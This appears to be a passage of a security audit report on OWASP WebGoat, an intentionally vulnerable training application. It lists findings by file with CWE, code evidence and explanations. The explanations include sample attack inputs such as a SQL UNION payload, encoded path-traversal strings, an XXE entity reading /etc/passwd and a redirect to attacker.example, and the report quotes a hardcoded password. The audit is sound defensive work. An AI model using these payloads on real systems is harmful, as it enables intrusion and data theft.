- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is used directly in a Spring `redirect:` view without validation or allowlisting. An attacker can supply an external URL, such as `https://attacker.example`, and the application will issue a 302 redirect to that untrusted site. This can be used for phishing, credential or token theft, or to bypass security controls that rely on the application’s redirect behavior.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java



_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java



### HIGH Path traversal in profile upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
        var uploadedFile = new File(uploadDirectory, fullName);
        uploadedFile.createNewFile();
        FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` value is used directly as a child path of `uploadDirectory` without sanitizing path separators. An attacker can supply a value such as `../../target/file` to escape the intended upload directory. The code creates and writes the file before any traversal check, allowing arbitrary file overwrite or creation within reachable directories. This can lead to data corruption, configuration tampering, or remote code execution if a writable web-accessible or sensitive file is targeted.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java



### [HIGH] Path traversal via insufficient sanitization of fullName
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
      return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The user-controlled `fullName` parameter is only filtered by removing literal `../` sequences, which is a bypassable path-traversal mitigation. Values such as `..` (if the parent class appends a slash) or `....//` / `....%2f` can survive or reduce to a traversal sequence after the single-pass replacement. If `ProfileUploadBase.execute` uses `fullName` to build a filesystem path, an attacker can cause the uploaded file to be written outside the intended profile directory, enabling arbitrary file write, file overwrite, or potential remote code execution depending on the deployment environment.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java



### [HIGH] Path traversal
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:101`
- **CWE**: CWE-22
- **Evidence**:
```
      var queryParams = request.getQueryString();
      if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
        return ResponseEntity.badRequest()
            .body("Illegal characters are not allowed in the query params");
      }
      try {
        var id = request.getParameter("id");
        var catPicture =
            new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The validation only checks the raw query string for literal `..` and `/`, but `request.getParameter("id")` decodes percent-encoded values. An attacker can bypass the check with an encoded traversal sequence such as `id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` (Unix) or an equivalent encoded backslash sequence on Windows. The resulting `File` path can resolve outside `catPicturesDirectory`, allowing disclosure of files such as `path-traversal-secret.jpg` and directory contents through the not-found handler.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java



### [HIGH] Zip Slip / Path Traversal in ZIP extraction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: An attacker can upload a ZIP file containing entry names with traversal sequences such as `../`. The code writes each ZIP entry to a path derived from the temporary directory without verifying that the resulting path remains inside `tmpZipDirectory`. This allows files to be written outside the intended extraction directory, potentially overwriting the user's profile image or other application files. Depending on filesystem permissions, this can lead to integrity compromise, privilege escalation, or remote code execution.

### [MEDIUM] Path Traversal in Uploaded ZIP Filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-controlled and is used directly to determine the destination path for the uploaded file. If the filename contains `../` or is an absolute path, `Path.resolve` can produce a path outside `tmpZipDirectory`, and `FileCopyUtils.copy` will write the uploaded bytes there. An authenticated attacker can therefore plant or overwrite files in any directory writable by the application, which may lead to integrity compromise or code execution if the file is later loaded or executed.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java



### [HIGH] Hardcoded credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```
    private static final Map<String, String> users =
        Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: The application embeds account names and passwords, including `admin/admin`, in source code. Anyone who can read the source or build artifacts can authenticate as these users, bypassing the intended credential controls and potentially gaining administrative access.

### [HIGH] Unverified client-controlled cookie used for authentication
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:90`
- **CWE**: CWE-565
- **Evidence**:
```
      String cookieUsername;
      try {
        cookieUsername = EncDec.decode(cookieValue).toLowerCase();
      } catch (Exception e) {
        // for providing some instructive guidance, we won't return 4xx error here
        return failed(this).output(e.getMessage()).build();
      }
      if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
          return success(this).build();
        }
```
- **Explanation**: The endpoint treats a client-supplied `spoof_auth` cookie as proof of identity. It decodes the cookie and accepts the decoded value as the authenticated username without verifying a signature, MAC, server secret, or random session binding. An attacker who can produce a cookie that decodes to a known username (for example `tom`) can be authenticated as that user, bypassing the credential login flow and causing unauthorized access or privilege escalation.

### [LOW] Authentication cookie missing HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
        newCookie.setPath("/WebGoat");
        newCookie.setSecure(true);
        response.addCookie(newCookie);
```
- **Explanation**: The `spoof_auth` cookie is used to authenticate the user but is not marked `HttpOnly`. If an XSS or other script-injection flaw exists, JavaScript can read the cookie and exfiltrate it, enabling session hijacking or replay of the authentication token.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java



### [HIGH] Insecure cookie encoding allows spoofing
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-327
- **Evidence**:
```java
    public static String encode(final String value) {
      if (value == null) {
        return null;
      }
  
      String encoded = value.toLowerCase() + SALT;
      encoded = revert(encoded);
      encoded = hexEncode(encoded);
      return base64Encode(encoded);
    }
  
    public static String decode(final String encodedValue) throws IllegalArgumentException {
      if (encodedValue == null) {
        return null;
      }
  
      String decoded = base64Decode(encodedValue);
      decoded = hexDecode(decoded);
      decoded = revert(decoded);
      return decoded.substring(0, decoded.length() - SALT.length());
    }
```
- **Explanation**: The “encoding” is only obfuscation: Base64, hex, reversal, and a fixed-length alphabetic suffix. It provides no confidentiality or integrity. Because `decode()` removes the last 10 characters without validating the salt, an attacker can decode any produced value and forge arbitrary values by appending any 10 characters before re-encoding. If this is used to protect a cookie, an attacker can spoof the cookie contents, potentially leading to authentication or authorization bypass.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java



### CRITICAL SQL injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
        query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `accountName` value is taken directly from the `userid_6a` request parameter and concatenated into a SQL string that is executed with `Statement.executeQuery`. An attacker can supply input such as `' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --` to break out of the string literal and execute arbitrary SQL, leading to unauthorized disclosure of sensitive data and potentially further data manipulation or database compromise.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java



### CRITICAL SQL Injection via Unparameterized Query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
      String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
```
- **Explanation**: The `action` value comes directly from the HTTP request parameter `action_string` and is concatenated into a SQL query that is executed with a raw `Statement`. An attacker can inject SQL metacharacters to alter the query logic, for example using `%' OR 1=1 --` to bypass filtering, `%' UNION SELECT ... --` to extract data from other tables, or stacked/DML statements where supported to modify or drop database objects. This can lead to unauthorized data disclosure, data tampering, denial of service, or full compromise of the underlying database.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java



### [HIGH] SQL injection in user query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
      String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter is concatenated directly into the SQL statement before a `PreparedStatement` is created. Only `Login_Count` is bound as a parameter, while `accountName` is inserted as raw SQL. An attacker can supply values such as `1 OR 1=1` or `1 UNION SELECT ...` in `userid` to alter the query logic, retrieve unauthorized rows from `user_data` or other tables, and potentially perform further database operations depending on the backend. This is a direct, exploitable SQL injection vulnerability.

### [LOW] Information exposure through error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209
- **Evidence**:
```
          return failed(this)
              .output(
                  sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
              .build();
```
- **Explanation**: When a `SQLException` occurs, the raw database exception message is returned to the client. This can disclose database type, schema details, column names, or other internal state, helping an attacker refine SQL injection or other attacks. The message should be logged server-side and a generic error returned.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java



### CRITICAL SQL injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement and executed via `Statement.executeQuery(query)`. An attacker can break out of the string literals and alter the query logic, for example by supplying `name` as `' OR '1'='1` or using `UNION SELECT` to read other tables. This allows authentication bypass, unauthorized data disclosure, and potentially further database compromise.

### MEDIUM Cross-site scripting via unescaped database output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
            table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Database values are inserted into an HTML table without output encoding. Because the same endpoint is vulnerable to SQL injection, an attacker can influence the returned result set to include HTML or script payloads. When the response is rendered as HTML, this can lead to stored or reflected cross-site scripting, allowing session hijacking, defacement, or further client-side attacks.

### LOW Information disclosure via verbose error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-209
- **Evidence**:
```
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
```
- **Explanation**: Raw `SQLException` messages are returned to the user. These messages can reveal database details, table or column names, SQL fragments, or driver behavior, which helps attackers refine SQL injection or other database attacks.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java



## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java



### [CRITICAL] Insecure deserialization of user-controlled XML via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
    XStream xstream = new XStream();
    xstream.setClassLoader(Contact.class.getClassLoader());
    xstream.alias("contact", ContactImpl.class);
    xstream.ignoreUnknownElements();
    Contact contact = null;

    try {
      if (!StringUtils.isEmpty(payload)) {
        payload =
            payload
                .replace("+", "")
                .replace("\r", "")
                .replace("\n", "")
                .replace("> ", ">")
                .replace(" <", "<");
      }
      contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The endpoint accepts an attacker-controlled `payload` and passes it directly to `XStream.fromXML()` without configuring an XStream security framework, type allowlist, or parser hardening. Although an alias is registered for `ContactImpl`, XStream can still deserialize arbitrary classes available in the classpath. An attacker can send crafted XML that instantiates dangerous classes or gadget chains, leading to remote code execution, denial of service, or sensitive data disclosure. The simple string replacements do not prevent XML deserialization attacks.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java



### HIGH Reflected Cross-Site Scripting
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
      cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: The `field1` request parameter is concatenated directly into an HTML string that is later returned via `output(cart.toString())`. If the client renders this output as HTML, an attacker can supply a value such as `<script>alert(1)</script>` in `field1` and cause arbitrary JavaScript execution in the victim’s browser within the WebGoat origin. This can lead to session hijacking, credential theft, or other client-side attacks.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java



### [HIGH] XML External Entity (XXE) injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
        Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The HTTP request body is untrusted and is parsed as XML with the non-secure flag (`false`). An attacker can supply a malicious `<!DOCTYPE>` containing external entities to read local files, perform SSRF, or cause denial of service. In this endpoint the parsed comment is also stored/used, allowing file contents such as the per-user `secret.txt` to be exposed or exfiltrated.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java



### CRITICAL XML External Entity (XXE) in StAX parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:71`
- **CWE**: CWE-611
- **Evidence**:
```
var xif = XMLInputFactory.newInstance();

      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }

      var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: The XML input is parsed with a StAX reader that is not configured to disable DTDs/external entities when `securityEnabled` is false. An attacker can submit a comment XML containing a DOCTYPE with an external entity (e.g., `file:///etc/passwd` or an internal network URL) or internal entity expansion; the parser resolves it during unmarshalling, enabling local file disclosure, SSRF, or denial of service.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java



### [HIGH] XML External Entity (XXE) injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The request body is attacker-controlled and is parsed as XML when the `Content-Type` header contains `xml`. The call passes `false` to `parseXml`, indicating non-secure XML parsing. If the underlying parser does not disable DOCTYPE declarations and external entity resolution, an attacker can supply a malicious XML document containing external entities to read local files, perform internal network requests, or trigger denial-of-service conditions such as entity expansion attacks.

### [LOW] Information disclosure via stack trace
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```
String error = ExceptionUtils.getStackTrace(e);
attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: When XML parsing fails, the full Java stack trace is returned to the client. An attacker can trigger parsing errors with malformed XML and use the disclosed stack trace to learn internal package names, file paths, framework versions, or other implementation details that may aid further exploitation.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java



### [HIGH] XML External Entity Injection (XXE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
        var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts raw user-controlled XML via `@RequestBody String commentStr` and passes it to `comments.parseXml(..., false)`. In this WebGoat lesson, the `false` flag indicates that secure XML parsing restrictions are not applied, allowing external entity resolution. An attacker can submit a malicious XML document containing external entities such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or internal URLs, causing the server to disclose local file contents, perform SSRF against internal services, or trigger XML-based denial-of-service attacks.

### [LOW] Sensitive stack trace disclosure in error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: When XML processing fails, the full exception stack trace is returned to the client. This can disclose internal class names, package structure, library versions, file paths, and other implementation details that help an attacker craft more targeted attacks or identify vulnerable components.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java



### CRITICAL Path Traversal in File Upload
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The attacker-controlled `multipartFile.getOriginalFilename()` is used directly in `Path.resolve` without normalization or containment checks. A filename such as `../../webapps/ROOT/evil.jsp` or an absolute path can escape `destinationDir`, allowing arbitrary file overwrite and deletion. An attacker can upload a JSP/Servlet or configuration file to a web-accessible or application-loaded location, leading to remote code execution, privilege escalation, or data destruction.

### LOW Information Disclosure of Server File Path
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the configured server-side upload directory to clients. This discloses internal file system layout and can facilitate reconnaissance and path-traversal attacks, such as the upload traversal above.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java



### [HIGH] Path traversal in static file resource handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
      registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` handler maps user-controlled request paths directly to a file-system location. Because no path containment validation is applied, an attacker can use dot-segment/encoded-slash sequences (e.g., `/files/..%2f..%2f..%2fetc%2fpasswd`) to escape the configured `fileLocation` and read arbitrary local files, potentially disclosing sensitive configuration, credentials, or private keys.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java



### [HIGH] Insecure plaintext password encoding
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```
    @Bean
    public NoOpPasswordEncoder passwordEncoder() {
      return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
    }
```
- **Explanation**: The application uses `NoOpPasswordEncoder`, so Spring Security compares submitted passwords to stored passwords without hashing. This means user credentials must be stored in plaintext (or in a reversible form) to authenticate. If the user store, logs, or backup is exposed, an attacker can read valid credentials and authenticate as users or perform credential stuffing.

### [MEDIUM] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: The app uses form login and session-based authentication, but CSRF protection is globally disabled. An attacker can submit state-changing requests on behalf of an authenticated victim using the victim's session cookie, because no CSRF token is required. This can lead to unauthorized data modification, file uploads, or other actions depending on the available endpoints.

### [HIGH] Missing authorization on file endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-862
- **Evidence**:
```
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The security filter chain permits unauthenticated GET requests to `/fileupload/**` and `/files/**` and unauthenticated POST requests to `/files`. An attacker can retrieve uploaded or private files without authentication and upload files without authentication. This can expose sensitive data and allow malicious files to be stored and served, or abuse storage.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java



_No vulnerabilities found._

## src/main/resources/application-webgoat.properties



### HIGH Sensitive Spring Actuator endpoints exposed
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The application exposes the Spring Boot Actuator `env`, `configprops`, and detailed `health` endpoints over the web. If these endpoints are reachable without authentication, an attacker can request `/actuator/env` and `/actuator/configprops` to enumerate environment variables, system properties, and configuration values. This may disclose sensitive data such as database credentials, OAuth client secrets, or keystore passwords, and the detailed health endpoint can reveal database state. The disclosed information can be used to pivot into further attacks against the application or its infrastructure.

### LOW Verbose stack traces exposed in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Setting `spring.web.error.include-stacktrace=always` causes Spring Boot to include full stack traces in error responses. An attacker who can trigger exceptions can obtain internal implementation details such as class names, package structure, library versions, and file paths. This information disclosure can help the attacker identify vulnerable components or craft more targeted attacks.

### MEDIUM Hardcoded default TLS keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the weak, hardcoded value `password` if `WEBGOAT_KEYSTORE_PASSWORD` is not set. If the application is deployed with SSL enabled but without overriding this value, the TLS private key is protected only by this default credential. An attacker who obtains the keystore file (for example, from the application package, source repository, or file disclosure) can load the keystore and potentially perform man-in-the-middle attacks or impersonate the server.

## src/main/resources/lessons/jwt/js/jwt-refresh.js



### HIGH Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
          data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is hardcoded in client-side JavaScript, so any user or attacker can view it by inspecting the page source or network traffic. An attacker can then use the exposed credentials to authenticate as `Jerry` and obtain valid access and refresh tokens, leading to unauthorized access to the application.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js



### HIGH DOM-based XSS via unsanitized lesson content
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The view inserts model-provided content directly as HTML without sanitization or escaping. If the lesson content model is influenced by an attacker (for example through user-supplied lesson data, a reflected value, or a compromised backend), the injected markup or script executes in the victim’s browser, allowing session theft, defacement, or actions performed as the authenticated user.

### HIGH DOM-based XSS via unsanitized assignment feedback
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
var s = this.removeSlashesFromJSON(feedback);
this.$curFeedback.html(polyglot.t(s) || "");
```
- **Explanation**: `feedback` comes from an AJAX response and is inserted into the DOM with `.html()`. `polyglot.t()` performs translation, not HTML encoding, and returns the original string when no translation exists. An attacker who can influence the response value can inject script that runs when the feedback is rendered.

### HIGH DOM-based XSS via unsanitized assignment output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:180`
- **CWE**: CWE-79
- **Evidence**:
```
var s = this.removeSlashesFromJSON(output);
this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: `output` from the AJAX response is similarly inserted as raw HTML. Any attacker-controlled HTML in the output field will execute in the victim’s session, enabling the same impact as reflected or stored XSS.

### MEDIUM DOM-based XSS in test parameter rendering
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```
this.$el.find('.lesson-content').html('test:' + param);
```
- **Explanation**: The debug/test method concatenates its argument into HTML without encoding. If `param` can be supplied by an attacker (for example through a URL parameter, debug endpoint, or other caller), this provides a direct DOM XSS sink.
